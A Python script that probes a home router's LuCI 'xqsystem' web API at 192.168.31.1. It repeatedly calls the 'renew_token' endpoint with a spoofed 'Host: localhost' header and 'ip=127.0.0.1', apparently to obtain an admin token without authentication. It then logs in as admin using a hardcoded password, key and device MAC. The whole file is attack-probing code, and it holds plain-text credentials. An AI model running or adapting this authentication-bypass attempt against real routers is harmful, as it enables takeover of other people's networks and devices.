#!/usr/bin/env python3
import socket, json, hashlib, time, random, urllib.parse
GW="192.168.31.1"; KEY="a2ffa5c9be07488bbb04a3a47d3c5f6a"; DEVID="30:e3:a4:7a:12:dc"; PWD="486486486"
sha=lambda s:hashlib.sha256(s.encode()).hexdigest()
def rawhttp(port,path,host="localhost",data=None,timeout=12):
    s=socket.socket(); s.settimeout(timeout); s.connect((GW,port))
    req=("POST " if data else "GET ")+path+" HTTP/1.1\r\nHost: "+host+"\r\nUser-Agent: Mozilla/5.0\r\n"
    if data: req+="Content-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n"%len(data)
    else: req+="\r\n"
    req+="Connection: close\r\n"
    s.sendall(req.encode()+(data or b"")); buf=b""
    while True:
        c=s.recv(65536)
        if not c: break
        buf+=c
    s.close()
    head,body=(buf.split(b"\r\n\r\n",1)+[b""])[:2] if b"\r\n\r\n" in buf else (buf,b"")
    out=b""; i=0
    while i<len(body):
        j=body.find(b"\r\n",i)
        if j<0: break
        try: sz=int(body[i:j].strip(),16)
        except: break
        if sz==0: break
        out+=body[j+2:j+2+sz]; i=j+2+sz+2
    return head.split(b"\r\n")[0],(out or body)

print("== renew_token Host:localhost ==")
for i in range(5):
    st,b=rawhttp(80,"/cgi-bin/luci/api/xqsystem/renew_token?ip=127.0.0.1")
    print(i,st,b[:200])
    time.sleep(1)
print("== renew_token Host:192.168.31.1 ==")
st,b=rawhttp(80,"/cgi-bin/luci/api/xqsystem/renew_token?ip=127.0.0.1",host="192.168.31.1")
print(st,b[:200])
print("== direct login ==")
for i in range(6):
    nonce="_".join(["0",DEVID,str(int(time.time())),str(random.randint(0,9999))])
    oldpwd=sha(nonce+sha(PWD+KEY))
    data=urllib.parse.urlencode({"username":"admin","password":oldpwd,"logtype":"2","nonce":nonce}).encode()
    st,b=rawhttp(80,"/cgi-bin/luci/api/xqsystem/login",data=data,timeout=10)
    print(i,st,b[:200])
    try:
        t=json.loads(b.decode()).get("token")
        if t: print("TOKEN",t); break
    except Exception: pass
    time.sleep(1.5)
